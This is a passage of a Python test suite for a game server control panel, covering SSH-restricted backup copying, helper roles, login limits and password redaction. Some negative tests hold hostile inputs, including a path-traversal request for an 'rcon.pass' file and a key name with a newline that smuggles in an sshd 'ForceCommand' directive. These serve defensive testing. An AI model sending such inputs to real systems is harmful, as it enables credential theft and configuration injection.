        self.assertIn(b"function Copy-Game", script)
        self.assertEqual(script.count(b"\r\n'@\r\n"), 1)  # what's in the middle can't end it early
        for left in (b"@SERVER@", b"@USER@", b"@COPIER@"):
            self.assertNotIn(left, script)
        script.decode("ascii")  # Windows would read anything else its own way
        self.cookie = ""
        self.assertEqual(self.ask("/api/minecraft/copies/windows")[0], 401)

    def root(self, *args, answer=None, sshd_ok=True):
        d = self.dir
        self.put("sshd", "#!/bin/bash\n" + ("exit 0" if sshd_ok else "exit 1"))
        os.chmod(f"{d}/sshd", 0o755)
        self.put("env", "MC_USER=minecraft\n")
        if answer is not None:
            self.put("copies.json", json.dumps(answer))
        env = {"PATH": f"{d}:/usr/bin:/bin", "FAKE": d, "CLASSYPANEL_CONFIG": f"{d}/config", "COPIES_KEYS": f"{d}/copy-keys",
               "COPIES_SSHD_CONF": f"{d}/sshd.conf", "COPIES_ENV": f"{d}/env", "COPIES_ANSWERS": f"{d}/copies.json"}
        return subprocess.run(["bash", f"{ROOT}/deploy/copies.sh", *args], capture_output=True, text=True, env=env)

    def lines(self):
        with open(f"{self.dir}/copy-keys") as f:
            return [line.split()[3] for line in f]

    def test_the_root_side_checks_again_and_keeps_deskpc(self):
        deskpc, mac, other = self.keys("deskpc", "macbook", "other")
        self.put("copy-keys", f"restrict {' '.join(deskpc.split()[:2])} classypanel-backup\n")  # what allow-copies.sh wrote before
        ran = self.root("refresh")
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertEqual(self.lines(), ["deskpc"])  # servers.json's copy_to
        self.put("copy-keys", f"restrict {' '.join(deskpc.split()[:2])} deskpc-backup\n")  # what the very first PC script named it
        self.assertEqual(self.root("refresh").returncode, 0)
        self.assertEqual(self.lines(), ["deskpc"])
        with open(f"{self.dir}/sshd.conf") as f:
            conf = f.read()
        for line in ("Match User minecraft", f"AuthorizedKeysFile {self.dir}/copy-keys", "ForceCommand /opt/classypanel/send-backup.sh", "ExposeAuthInfo yes", "PermitTTY no"):
            self.assertIn(line + "\n", conf)
        self.assertIn("reload ssh", self.called())
        ran = self.root(answer={"do": "add", "name": "macbook", "key": mac})
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertEqual(self.lines(), ["deskpc", "macbook"])
        self.assertFalse(os.path.exists(f"{self.dir}/copies.json"))  # used once
        self.assertIn("already let in, as macbook", self.root("add", "laptop", mac).stdout)
        self.assertEqual(self.root("add", "macbook", other).returncode, 0)  # a new key for the same computer
        with open(f"{self.dir}/copy-keys") as f:
            self.assertEqual(f.read().splitlines()[1], f"restrict {' '.join(other.split()[:2])} macbook")
        for bad in ({"do": "add", "name": "x y", "key": mac}, {"do": "add", "name": "ok", "key": "ssh-ed25519 short"},
                    {"do": "add", "name": "ok", "key": mac.split()[1]}, {"do": "add", "name": "ok\nForceCommand", "key": mac},
                    {"do": "reboot", "name": "ok"}, {}):
            ran = self.root(answer=bad)
            self.assertNotEqual(ran.returncode, 0, bad)
            self.assertIn("ERROR", ran.stdout, bad)
        self.assertEqual(self.lines(), ["deskpc", "macbook"])
        ran = self.root("add", "laptop", self.keys("laptop")[0], sshd_ok=False)  # sshd -t says no
        self.assertIn("the old ones are back", ran.stdout)
        self.assertEqual(self.lines(), ["deskpc", "macbook"])
        for i in range(8):
            self.assertEqual(self.root("add", f"pc{i}", self.keys(f"pc{i}")[0]).returncode, 0)
        self.assertIn("10 computers is the most", self.root("add", "one-more", self.keys("one-more")[0]).stdout)
        self.assertEqual(self.root("remove", "macbook").returncode, 0)
        self.assertNotIn("macbook", self.lines())
        self.assertIn("no computer called macbook", self.root("remove", "macbook").stdout)
        for name in ["deskpc"] + [f"pc{i}" for i in range(8)]:
            self.root("remove", name)
        self.assertFalse(os.path.exists(f"{self.dir}/copy-keys") or os.path.exists(f"{self.dir}/sshd.conf"))  # nobody left: nothing in the SSH settings

    def test_the_mac_and_linux_script_keeps_three_ages(self):
        d, home = self.dir, f"{self.dir}/home"
        base = f"{d}/mc"
        os.makedirs(f"{base}/backups")
        os.makedirs(f"{home}/.classypanel-copies")
        # ssh, as far as the script can tell: the server's send-backup.sh, with this key's name.
        key, = self.keys("laptop")
        self.put("copy-keys", f"restrict {' '.join(key.split()[:2])} laptop\n")
        self.put("auth", f"publickey {' '.join(key.split()[:2])}\n")
        self.put("logger", f'#!/bin/bash\necho "$*" >> {d}/logged')
        self.put("ssh", f'#!/bin/bash\nexport SSH_ORIGINAL_COMMAND="${{@: -1}}" SSH_USER_AUTH={d}/auth MC_BASE={base} COPIES_KEYS={d}/copy-keys\n'
                        f'exec bash {ROOT}/deploy/send-backup.sh')
        for tool in ("logger", "ssh"):
            os.chmod(f"{d}/{tool}", 0o755)
        with open(f"{home}/.classypanel-copies/settings", "w") as f:
            f.write(f"SERVER=192.168.1.20\nSERVER_USER=minecraft\nFOLDER={home}/copies\nNAME=laptop\n")

        def backup(stamp):
            name = f"server-{stamp}.tar.gz"
            with open(f"{base}/backups/{name}", "wb") as f:
                f.write(stamp.encode() * 100)
            with open(f"{base}/backups/{name}.sha256", "w") as f:
                f.write(f"{hashlib.sha256(stamp.encode() * 100).hexdigest()}  {name}\n")

        def copy():
            return subprocess.run(["bash", f"{ROOT}/mac-linux/classypanel-copies.sh", "copy"], capture_output=True, text=True,
                                  env={"PATH": f"{d}:/usr/bin:/bin", "HOME": home, "COPIES_RESERVE": "0"})

        def held():
            return {slot: sorted(n for n in os.listdir(f"{home}/copies/{slot}") if n.endswith(".gz")) for slot in ("daily", "weekly", "monthly")}
        for stamp in ("2026-01-01-12-00", "2026-01-03-12-00", "2026-01-09-12-00", "2026-02-12-12-00"):
            backup(stamp)
            ran = copy()
            self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertEqual(held(), {"daily": ["server-2026-02-12-12-00.tar.gz"], "weekly": ["server-2026-01-09-12-00.tar.gz"],
                                  "monthly": ["server-2026-01-03-12-00.tar.gz"]})  # the outgoing weekly one
        self.assertIn("Already have the newest backup", copy().stdout)
        with open(f"{d}/logged") as f:
            self.assertEqual(f.read().splitlines()[-1], "-t mc-offsite OK: laptop has a verified copy of server-2026-02-12-12-00.tar.gz (3 kept)")
        # A download that doesn't match is never kept, and the server hears about it.
        backup("2026-02-13-12-00")
        with open(f"{base}/backups/server-2026-02-13-12-00.tar.gz.sha256", "w") as f:
            f.write("0" * 64 + "\n")
        ran = copy()
        self.assertNotEqual(ran.returncode, 0)
        self.assertIn("three downloads in a row did not match", ran.stdout)
        self.assertEqual(held()["daily"], ["server-2026-02-12-12-00.tar.gz"])
        with open(f"{d}/logged") as f:
            self.assertEqual(f.read().splitlines()[-1], "-t mc-offsite ERROR: laptop could not make or verify a copy. See log.txt there.")
        # A saved copy that went bad is found at the weekly recheck, and set aside.
        os.utime(f"{home}/.classypanel-copies/last-recheck", (0, 0))
        with open(f"{home}/copies/weekly/server-2026-01-09-12-00.tar.gz", "ab") as f:
            f.write(b"rot")
        os.remove(f"{base}/backups/server-2026-02-13-12-00.tar.gz.sha256")
        self.assertIn("DAMAGED: server-2026-01-09-12-00.tar.gz in weekly", copy().stdout)
        self.assertEqual(held()["weekly"], [])

    def other_side(self, base, ident="zomboid"):
        """What classypanel-zomboid-copies@.service does: the same script as the zomboid user, one run for each connection."""
        class Side(socketserver.StreamRequestHandler):
            def handle(self):
                subprocess.run(["bash", f"{ROOT}/deploy/send-backup.sh"], stdin=self.request, stdout=self.request, stderr=subprocess.DEVNULL,
                               env={"PATH": "/usr/bin:/bin", "MC_BASE": base, "COPIES_SIDE": ident})
        side = socketserver.ThreadingUnixStreamServer(f"{self.dir}/classypanel-{ident}-copies.sock", Side)
        threading.Thread(target=side.serve_forever, daemon=True).start()
        self.addCleanup(side.server_close)
        self.addCleanup(side.shutdown)

    def test_copies_of_both_games(self):
        d, home, bases = self.dir, f"{self.dir}/home", {"mc": f"{self.dir}/mc", "pz": f"{self.dir}/pz", "mc2": f"{self.dir}/mc2"}
        for base in bases.values():
            os.makedirs(f"{base}/backups")
        os.makedirs(f"{home}/.classypanel-copies")
        key, = self.keys("laptop")
        self.put("copy-keys", f"restrict {' '.join(key.split()[:2])} laptop\n")
        self.put("auth", f"publickey {' '.join(key.split()[:2])}\n")
        self.put("logger", f'#!/bin/bash\necho "$*" >> {d}/logged')
        self.put("ssh", f'#!/bin/bash\nexport SSH_ORIGINAL_COMMAND="${{@: -1}}" SSH_USER_AUTH={d}/auth MC_BASE={bases["mc"]} COPIES_KEYS={d}/copy-keys COPIES_SOCKETS={d}\n'
                        f'exec bash {ROOT}/deploy/send-backup.sh')
        for tool in ("logger", "ssh"):
            os.chmod(f"{d}/{tool}", 0o755)
        with open(f"{home}/.classypanel-copies/settings", "w") as f:
            f.write(f"SERVER=192.168.1.20\nSERVER_USER=minecraft\nFOLDER={home}/copies\nNAME=laptop\n")
        env = {"PATH": f"{d}:/usr/bin:/bin", "HOME": home, "COPIES_RESERVE": "0"}

        def backup(game, stamp, size=100):
            made = f"{game} {stamp}".encode() * size
            with open(f"{bases[game]}/backups/server-{stamp}.tar.gz", "wb") as f:
                f.write(made)
            with open(f"{bases[game]}/backups/server-{stamp}.tar.gz.sha256", "w") as f:
                f.write(f"{hashlib.sha256(made).hexdigest()}  server-{stamp}.tar.gz\n")
            return made

        def copy():
            ran = subprocess.run(["bash", f"{ROOT}/mac-linux/classypanel-copies.sh", "copy"], capture_output=True, text=True, env=env)
            with open(f"{d}/logged") as f:
                logged = f.read().splitlines()
            os.remove(f"{d}/logged")
            return ran, logged

        def ssh(command):
            return subprocess.run([f"{d}/ssh", command], capture_output=True, env=env)
        backup("mc", "2026-01-01-12-00")
        self.assertEqual(ssh("games").stdout, b"minecraft\n")
        self.other_side(bases["pz"])
        self.assertEqual(ssh("games").stdout, b"minecraft\nzomboid\n")
        ran, logged = copy()  # a zomboid world that was never played
        self.assertEqual((ran.returncode, logged), (0, ["-t mc-offsite OK: laptop has a verified copy of server-2026-01-01-12-00.tar.gz (1 kept)"]), ran.stdout + ran.stderr)
        self.assertIn("zomboid: There's no backup yet", ran.stdout)
        made = backup("pz", "2026-01-01-12-00", 200000)
        ran, logged = copy()
        self.assertEqual((ran.returncode, logged[-1]), (0, "-t pz-offsite OK: laptop has a verified copy of server-2026-01-01-12-00.tar.gz (1 kept)"), ran.stdout + ran.stderr)
        with open(f"{home}/copies/zomboid/daily/server-2026-01-01-12-00.tar.gz", "rb") as f:
            self.assertEqual(f.read(), made)
        self.assertEqual(os.listdir(f"{home}/copies/weekly"), [])
        # One game that goes wrong doesn't stop the other.
        backup("mc", "2026-01-02-12-00")
        self.put("mc/backups/server-2026-01-02-12-00.tar.gz.sha256", "0" * 64 + "\n")
        backup("pz", "2026-01-02-12-00")
        ran, logged = copy()
        self.assertNotEqual(ran.returncode, 0)
        self.assertEqual([line.split(":")[0] for line in logged], ["-t mc-offsite ERROR", "-t pz-offsite OK"])
        # The key can't do anything else, on either side.
        for bad in ("get ../rcon.pass zomboid", "get server-2030-01-01-00-00.tar.gz zomboid", "newest zomboid zomboid", "id zomboid", "zomboid", "newest x", "done x 1 zomboid"):
            self.assertNotEqual(ssh(bad).returncode, 0, bad)
            self.assertEqual(ssh(bad).stdout, b"", bad)
        with socket.socket(socket.AF_UNIX) as s:
            s.connect(f"{d}/classypanel-zomboid-copies.sock")
            s.sendall(b"done server-2026-01-01-12-00.tar.gz 3\n")
            self.assertEqual(s.recv(100), b"")
        # Another server of a game that's here has its own copies too.
        self.other_side(bases["mc2"], "minecraft2")
        self.assertEqual(ssh("games").stdout, b"minecraft\nminecraft2\nzomboid\n")
        made = backup("mc2", "2026-01-02-12-00")
        os.remove(f"{bases['mc']}/backups/server-2026-01-02-12-00.tar.gz.sha256")
        ran, logged = copy()
        self.assertEqual((ran.returncode, logged[1]), (0, "-t mc-offsite-minecraft2 OK: laptop has a verified copy of server-2026-01-02-12-00.tar.gz (1 kept)"), ran.stdout + ran.stderr)
        with open(f"{home}/copies/minecraft2/daily/server-2026-01-02-12-00.tar.gz", "rb") as f:
            self.assertEqual(f.read(), made)
        self.assertEqual(ssh("newest minecraft3").stdout, b"")
        self.assertEqual(ssh("newest minecraft22x").stdout, b"")

    def test_a_new_server_has_no_copies_yet(self):
        """That's no reason to say the script is too old, or to warn, until a computer copied something after its first backup."""
        with unittest.mock.patch.object(panel, "last_copies", lambda server: [{"name": "deskpc", "time": server["copied"], "failed": False}]):
            servers = {"minecraft": {"id": "minecraft", "players": "minecraft", "copy_tag": "a", "copied": 5000}, "minecraft2": {"id": "minecraft2", "players": "minecraft", "copy_tag": "b", "copied": None}}
            for made, said in (([], (False, True)), ([9000, 6000], (False, True)), ([9000, 4000], (True, False))):
                fake = types.SimpleNamespace(servers=servers, backups=lambda server: {"items": [{"time": at} for at in made]})  # noqa: B023
                copy, = panel.Panel.copies(fake, servers["minecraft2"])
                self.assertEqual((copy["again"], copy["soon"]), said, made)

    def test_both_games_have_the_same_computers(self):
        self.stop()
        with open(f"{self.dir}/config") as f:
            config = json.load(f)
        mine = config["servers"][0]
        config["servers"] = [mine, {**mine, "id": "zomboid", "tab": "zomboid", "copy_tag": "pz-offsite"}]
        for key in ("user", "copy_to"):
            config["servers"][1].pop(key, None)
        self.put("config", json.dumps(config))
        self.launch()
        self.sign_in()
        key, = self.keys("deskpc")
        self.put("copy-keys", f"restrict {' '.join(key.split()[:2])} classypanel-backup\n")
        self.put("copies", json.dumps({"MESSAGE": "OK: deskpc has a verified copy of server-2026-01-01-12-00.tar.gz (3 kept)", "__REALTIME_TIMESTAMP": str(int(time.time() * 1e6))}))
        listed = {game: self.ask(f"/api/{game}/copies", {"do": "list"})[1] for game in ("minecraft", "zomboid")}
        self.assertEqual([(one["user"], one["copies"][0]["name"], bool(one["copies"][0]["time"]), one["copies"][0]["again"]) for one in listed.values()],
                         [("minecraft", "deskpc", True, False), ("minecraft", "deskpc", False, True)])  # its script is from before zomboid's went along


class HelpersTest(unittest.TestCase):
    """People the owner lets in: a moderator runs the game with players, a viewer only looks. The rest stays the owner's."""
    more_env = {}

    def settings(self, config):
        pass

    def invite(self, name="BlockyBea", role="moderator"):
        status, answer = self.ask("/api/helpers", {"do": "add", "name": name, "role": role})
        self.assertEqual(status, 200, answer)
        self.assertRegex(answer["code"], r"^[A-Z2-9]{4}-[A-Z2-9]{4}-[A-Z2-9]{4}$")
        return answer["code"], answer["id"]

    def join(self, code, password="a long password"):
        owner, self.cookie = self.cookie, ""
        status, answer = self.ask("/api/join", {"code": code, "password": password})
        helper = self.headers["Set-Cookie"].split(";")[0] if status == 200 else ""
        self.cookie = owner
        return status, helper

    def as_(self, cookie, path, body=None):
        owner, self.cookie = self.cookie, cookie
        try:
            return self.ask(path, body)
        finally:
            self.cookie = owner

    def test_an_invite_makes_a_helper(self):
        self.sign_in()
        code, ident = self.invite()
        listed = self.ask("/api/helpers", {"do": "list"})[1]["helpers"]
        self.assertEqual([(h["name"], h["role"], h["invited"]) for h in listed], [("BlockyBea", "moderator", True)])
        with open(os.path.join(self.dir, "helpers.json")) as f:
            self.assertNotIn(code.replace("-", ""), f.read())  # only a fingerprint of the code is kept
        self.assertEqual(os.stat(os.path.join(self.dir, "helpers.json")).st_mode & 0o777, 0o600)
        self.assertEqual(self.join("ABCD-EFGH-JKMN")[0], 403)
        self.assertEqual(self.join(code, "short")[0], 400)
        status, helper = self.join(code.lower().replace("-", " "))  # however it's typed
        self.assertEqual(status, 200)
        self.assertEqual(self.as_(helper, "/api/state?server=minecraft")[1]["me"], {"id": ident, "name": "BlockyBea", "role": "moderator", "console": False})
        self.assertEqual(self.join(code)[0], 403)  # once only
        self.assertFalse(self.ask("/api/helpers", {"do": "list"})[1]["helpers"][0]["invited"])
        # from then on, with their name
        owner, self.cookie = self.cookie, ""
        self.assertEqual(self.ask("/api/login", {"name": "blockybea", "password": "a long password"})[0], 200)
        self.assertEqual(self.ask("/api/login", {"name": "BlockyBea", "password": "correct horse"})[0], 403)  # not the owner's
        self.assertEqual(self.ask("/api/login", {"name": "Nobody", "password": "a long password"})[0], 403)
        self.cookie = owner
        self.assertEqual(self.ask("/api/state?server=minecraft")[1]["me"]["role"], "owner")

    def test_the_history_says_who(self):
        self.sign_in()
        code, ident = self.invite("Alex")
        _, helper = self.join(code)
        line = lambda text: json.dumps({"__REALTIME_TIMESTAMP": "5000000", "MESSAGE": text if text.startswith("did") else f"did minecraft: {text}", "_SYSTEMD_UNIT": "classypanel.service"}) + "\n"
        self.put("chat", line("by owner: restarted the server") + line(f"by {ident}/Alex: kicked Some_1") + line("by 0123456789ab/Sam: started the server") + line("backup made") +
                 line(f"did all: by owner: gave <{ident}/Alex> the console"))
        told = lambda cookie: [e["text"] for e in self.as_(cookie, "/api/minecraft/events")[1]["events"]]
        self.assertEqual(sorted(told(self.cookie)), ["Alex kicked Some_1", "Sam started the server", "backup made", "you gave Alex the console", "you restarted the server"])
        self.as_(helper, "/api/name", {"name": "Lex"})  # the newest name, also in what happened before
        self.assertEqual(sorted(told(self.cookie))[:2], ["Lex kicked Some_1", "Sam started the server"])
        self.assertIn("you gave Lex the console", told(self.cookie))
        self.assertEqual({"Sam started the server", "backup made", "the owner restarted the server", "you kicked Some_1"}, set(told(helper)))  # nothing about accounts

    def test_they_pick_their_own_name(self):
        self.sign_in()
        self.invite("Taken")
        code, ident = self.invite("Alex from work")
        def join(name):
            owner, self.cookie = self.cookie, ""
            try:
                return self.ask("/api/join", {"code": code, "password": "a long password", "name": name})[0]
            finally:
                self.cookie = owner
        for bad, status in (("taken", 409), ("Tak.en", 409), ("Owner", 409), ("the-owner", 409), ("you", 409), ("a: b", 400), ("x" * 31, 400)):
            self.assertEqual(join(bad), status, bad)
        self.assertEqual(join(" lex  "), 200)
        listed = {h["id"]: h for h in self.ask("/api/helpers", {"do": "list"})[1]["helpers"]}
        self.assertEqual(listed[ident]["name"], "lex")
        self.assertNotIn("before", listed[ident])

    def test_a_name_can_change_later(self):
        self.sign_in()
        code, ident = self.invite("Alex")
        _, helper = self.join(code)
        def enters(name, password="a long password"):
            owner, self.cookie = self.cookie, ""
            try:
                return self.ask("/api/login", {"name": name, "password": password})[0]
            finally:
                self.cookie = owner
        self.assertEqual(self.as_(helper, "/api/name", {"name": "Lexie"})[0], 200)
        self.assertEqual(self.as_(helper, "/api/state?server=minecraft")[1]["me"]["name"], "Lexie")  # still signed in
        self.assertEqual((enters("lexie"), enters("alex"), enters("alex", "a wrong password")), (200, 200, 403))  # the one they know works too
        self.assertEqual(self.as_(helper, "/api/name", {"name": " Lex  2 "}), (200, {"name": "Lex 2"}))
        self.assertEqual((enters("Lex 2"), enters("Lexie"), enters("Alex")), (200, 200, 200))
        third = self.invite("Riley")
        _, riley = self.join(third[0])
        for name in ("Alex", "al-ex", "Lexie"):  # a friend's earlier name still signs them in, so only the owner gives it away
            self.assertEqual(self.as_(riley, "/api/name", {"name": name})[0], 409, name)
        self.assertEqual(self.as_(helper, "/api/name", {"name": "Lexie"})[0], 200)  # their own is fine
        self.assertEqual(self.as_(helper, "/api/name", {"name": "Lex 2"})[0], 200)
        self.ask("/api/helpers", {"do": "remove", "id": third[1]})
        code, other = self.invite("Alex")  # a name nobody uses now is free, and from then on it's theirs alone
        self.assertEqual(self.join(code, "another long one")[0], 200)
        self.assertEqual((enters("alex"), enters("alex", "another long one"), enters("lexie")), (403, 200, 200))
        for bad, status in (("alex", 409), ("owner", 409), ("", 400), ("<b>", 400)):
            self.assertEqual(self.as_(helper, "/api/name", {"name": bad})[0], status, bad)
        self.assertEqual(self.as_(helper, "/api/helpers", {"do": "name", "id": other, "name": "x"})[0], 403)
        self.assertEqual(self.as_(helper, "/api/name", {"name": "x", "id": other})[1], {"name": "x"})  # only ever their own
        self.assertEqual({h["id"]: h["name"] for h in self.ask("/api/helpers", {"do": "list"})[1]["helpers"]}, {ident: "x", other: "Alex"})
        self.assertNotEqual(self.ask("/api/name", {"name": "boss"})[0], 200)  # the owner is the owner
        self.assertEqual(self.as_(helper, "/api/name", {"name": "y"})[0], 429)  # not all day long

    def test_a_name_is_theirs_once_they_joined(self):
        self.sign_in()
        code, ident = self.invite("Alx")
        name = lambda new: self.ask("/api/helpers", {"do": "name", "id": ident, "name": new})
        self.assertEqual((name("owner")[0], name("")[0]), (409, 400))
        status, answer = name("Alex")  # a typo on the invite
        self.assertEqual((status, [(h["name"], h["named"]) for h in answer["helpers"]]), (200, [("Alex", False)]))
        _, helper = self.join(code)
        self.assertEqual(self.as_(helper, "/api/state?server=minecraft")[1]["me"]["name"], "Alex")
        self.assertEqual(name("Bob")[0], 403)
        self.ask("/api/helpers", {"do": "invite", "id": ident})  # a new link doesn't give it back
        self.assertEqual(name("Bob")[0], 403)
        self.assertEqual([(h["name"], h["named"]) for h in self.ask("/api/helpers", {"do": "list"})[1]["helpers"]], [("Alex", True)])

    def test_names_and_roles_are_checked(self):
        self.sign_in()
        for bad in ({"name": "", "role": "viewer"}, {"name": "a" * 31, "role": "viewer"}, {"name": "<b>x</b>", "role": "viewer"},
                    {"name": "Bea", "role": "owner"}, {"name": "Bea", "role": "admin"}):
            self.assertEqual(self.ask("/api/helpers", {"do": "add", **bad})[0], 400, bad)
        self.invite("Bea")
        self.assertEqual(self.ask("/api/helpers", {"do": "add", "name": "bea", "role": "viewer"})[0], 409)
        self.assertEqual(self.ask("/api/helpers", {"do": "add", "name": "Owner", "role": "viewer"})[0], 409)

    def test_a_moderator_runs_the_game_and_nothing_else(self):
        self.sign_in()
        _, helper = self.join(self.invite()[0])
        for path in ("/api/minecraft/command", "/api/minecraft/player", "/api/minecraft/restart", "/api/minecraft/start"):
            self.assertNotEqual(self.as_(helper, path, {"command": "list", "do": "kick", "name": "x"})[0], 403, path)
        for path in ("/api/minecraft/backup", "/api/minecraft/restore", "/api/minecraft/delete", "/api/minecraft/apply",
                     "/api/minecraft/rule", "/api/minecraft/event", "/api/password", "/api/minecraft/times", "/api/minecraft/files", "/api/minecraft/updates",
                     "/api/notifications", "/api/helpers", "/api/minecraft/far"):
            status, answer = self.as_(helper, path, {"do": "list", "op": "read"})
            self.assertEqual(status, 403, path)
            self.assertIn("only the owner", answer["error"])
        for path in ("/api/state?server=minecraft", "/api/about", "/api/minecraft/events", "/api/minecraft/history"):
            self.assertEqual(self.as_(helper, path)[0], 200, path)
        self.assertNotEqual(self.as_(helper, "/api/minecraft/files", {"op": "players"})[0], 403)  # the players page

    def test_a_viewer_only_looks(self):
        self.sign_in()
        _, helper = self.join(self.invite("MossyMo", "viewer")[0])
        for action in ("start", "restart", "stop", "command", "player", "cancel", "whenempty"):
            self.assertEqual(self.as_(helper, f"/api/minecraft/{action}", {})[0], 403, action)
        self.assertEqual(self.as_(helper, "/api/state?server=minecraft")[0], 200)
        self.assertEqual(self.calls(), [])
        self.assertEqual(self.as_(helper, "/api/logout", {})[0], 200)

    def test_the_owner_can_change_or_end_it(self):
        self.sign_in()
        code, ident = self.invite("MossyMo", "viewer")
        _, helper = self.join(code)
        self.assertEqual(self.as_(helper, "/api/minecraft/start", {})[0], 403)
        self.ask("/api/helpers", {"do": "role", "id": ident, "role": "moderator"})
        self.assertNotEqual(self.as_(helper, "/api/minecraft/start", {})[0], 403)  # right away, no new sign-in
        # a new code: the old password stops working, and every device is signed out
        new = self.ask("/api/helpers", {"do": "invite", "id": ident})[1]["code"]
        self.assertEqual(self.as_(helper, "/api/state")[0], 401)
        self.assertEqual(self.join(code)[0], 403)
        _, helper = self.join(new, "another long one")
        self.assertEqual(self.as_(helper, "/api/state")[0], 200)
        self.ask("/api/helpers", {"do": "remove", "id": ident})
        self.assertEqual(self.as_(helper, "/api/state")[0], 401)
        self.assertEqual(self.ask("/api/helpers", {"do": "list"})[1]["helpers"], [])
        self.assertEqual(self.ask("/api/helpers", {"do": "remove", "id": ident})[0], 404)

    def test_what_is_only_for_the_owner(self):
        """Who has access and who signs in, and the names of the owner's other computers: not in the history, the console, a search or the backups."""
        self.sign_in()
        self.put("copy-keys", f"restrict ssh-ed25519 {'A' * 68} deskpc\n")
        mine, copier = {"_SYSTEMD_UNIT": "classypanel.service"}, {"SYSLOG_IDENTIFIER": "mc-offsite"}
        copied, stuck = "OK: deskpc has a verified copy of server-2026-12-20-12-00.tar.gz (2 kept)", "ERROR: deskpc could not make or verify a copy. See log.txt there."
        line = lambda text, **more: json.dumps({"__CURSOR": "s=1;i=1", "__REALTIME_TIMESTAMP": "6000000", "MESSAGE": text, **more})  # noqa: E731
        self.put("copies", line(copied))
        self.put("chat", "\n".join([line("did all: added MossyMo as a viewer", **mine), line("failed all: someone typed a wrong password", **mine), line("did minecraft: pressed start", **mine),
                                    line(copied, **copier), line(stuck, **copier), line("OK: server-2026-01-02-12-00.tar.gz (3.2G, 104s)", SYSLOG_IDENTIFIER="mc-backup")]) + "\n")
        events = lambda cookie: [e["text"] for e in self.as_(cookie, "/api/minecraft/events")[1]["events"]][::-1]  # noqa: E731
        backups = lambda cookie: self.as_(cookie, "/api/state?server=minecraft")[1]["backups"]  # noqa: E731
        self.assertEqual(len(events(self.cookie)), 6)
        self.assertEqual((backups(self.cookie)["copy_to"], [c["name"] for c in backups(self.cookie)["copies"]]), ("deskpc", ["deskpc"]))
        for name, role in (("BlockyBea", "moderator"), ("MossyMo", "viewer")):
            _, helper = self.join(self.invite(name, role)[0])
            self.assertEqual(events(helper), ["pressed start", "backup made, 3.2 gb"], role)
            self.assertEqual([backups(helper)[key] for key in ("copies", "copy", "copy_to")], [[], None, None])
            self.assertEqual(len(backups(helper)["items"]), 2)
            for path in ("/api/state?server=minecraft", "/api/minecraft/search?q=deskpc"):  # what the console asks the journal for
                self.put("calls", "")
                self.as_(helper, path)
                with open(os.path.join(self.dir, "calls")) as f:
                    asked = f.read()
                self.assertIn("SYSLOG_IDENTIFIER=mc-backup", asked, path)
                self.assertNotIn("SYSLOG_IDENTIFIER=mc-offsite", asked, path)
        self.put("calls", "")
        self.ask("/api/state?server=minecraft")
        with open(os.path.join(self.dir, "calls")) as f:
            self.assertIn("SYSLOG_IDENTIFIER=mc-offsite", f.read())

    def test_passwords_and_keys_in_text(self):
        for text, shown in {"* Password=my own words": "* Password=(hidden)", "* PVP=true\n* DiscordToken=abc\n* Open=true": "* PVP=true\n* DiscordToken=(hidden)\n* Open=true",
                            "* Password=": "* Password=", "bob created joe with password hunter2": "bob created joe with password (hidden)",
                            '{"token": "abc def", "a": 1}': '{"token": (hidden), "a": 1}', "bob issued server command: /login hunter2": "bob issued server command: /login (hidden)",
                            "see https://discord.com/api/webhooks/12/ab": "see https://discord.com/api/webhooks/(hidden)", 'adduser "bob" "pw"': 'adduser "bob" (hidden)',
                            "joe from 203.0.113.9:5555": "joe from (hidden):5555", "the password is easy to guess": "the password is easy to guess",
                            'changeoption Password "pw"': "changeoption Password (hidden)", "changeoption PVP true": "changeoption PVP true", "Option : Password is now : pw": "Option : Password is now : (hidden)",
                            'setpassword "bob b" "pw"': 'setpassword "bob b" (hidden)'}.items():
            self.assertEqual(panel.for_helpers(text), shown)
        began = time.monotonic()
        for text in ("password" * 500, "token:" * 700, "with password" + " " * 4000, "\n" * 4000, "=" * 4000):
            panel.for_helpers(text)
        self.assertLess(time.monotonic() - began, 1)

    def test_what_a_moderators_console_answers(self):
        self.sign_in()
        code, ident = self.invite()
        self.assertEqual(self.ask("/api/helpers", {"do": "console", "id": ident, "on": True})[0], 200)
        _, helper = self.join(code)
        self.assertEqual(self.as_(helper, "/api/minecraft/command", {"command": "banlist"})[1]["reply"], "joe (hidden) banned\n* Password=(hidden)")
        self.assertIn("203.0.113.9", self.ask("/api/minecraft/command", {"command": "banlist"})[1]["reply"])

    def test_a_password_in_the_wrong_box_is_not_kept(self):
        self.sign_in()
        self.invite()
        self.cookie = ""
        for name in ("my real password", "blockybea", ""):
            self.assertEqual(self.ask("/api/login", {"name": name, "password": "nope"})[0], 403)
        self.process.terminate()
        said = [line for line in self.process.communicate()[1].splitlines() if "wrong password" in line]
        self.launch()
        self.assertEqual(said, ["failed all: someone typed a wrong password with a name that isn't here", "failed all: someone typed a wrong password for BlockyBea",
                                "failed all: someone typed a wrong password"])

    def device(self):
        """The cookie that remembers this device, from the last answer."""
        return next((c.split(";")[0] for c in self.headers.get_all("Set-Cookie") or [] if c.startswith("classypanel-device=")), "")

    def test_a_helper_signing_in_gives_nobody_more_tries(self):
        self.sign_in()
        code, _ = self.invite()
        self.join(code)
        self.cookie, seen = "", []
        for turn in range(12):
            seen.append(self.ask("/api/login", {"password": f"guess {turn}"})[0])
            if turn < 4:
                self.assertEqual(self.ask("/api/login", {"name": "BlockyBea", "password": "a long password"})[0], 200)
        self.assertEqual(seen, [403] * 5 + [429] * 7)

    def test_a_stranger_cannot_keep_a_known_device_out(self):
        self.sign_in()
        mine = self.device()
        self.assertTrue(mine)
        code, _ = self.invite()
        self.join(code)
        theirs = self.device()
        self.cookie = ""
        for _ in range(5):
            self.assertEqual(self.ask("/api/login", {"password": "nope"})[0], 403)
        right = {"password": "correct horse"}
        self.assertEqual(self.ask("/api/login", right)[0], 429)  # a device nobody knows waits
        self.assertEqual(self.as_(theirs, "/api/login", right)[0], 429)  # a helper's device is only known for the helper
        self.assertEqual(self.as_("classypanel-device=made-up", "/api/login", right)[0], 429)
        self.assertEqual(self.as_(mine, "/api/login", right)[0], 200)
        self.assertEqual(self.device(), "")  # it has its cookie already
        for _ in range(5):  # but it has a limit of its own
            self.assertEqual(self.as_(mine, "/api/login", {"password": "nope"})[0], 403)
        self.assertEqual(self.as_(mine, "/api/login", right)[0], 429)
        self.assertEqual(self.as_(mine, "/api/state")[0], 401)  # and it signs nobody in by itself

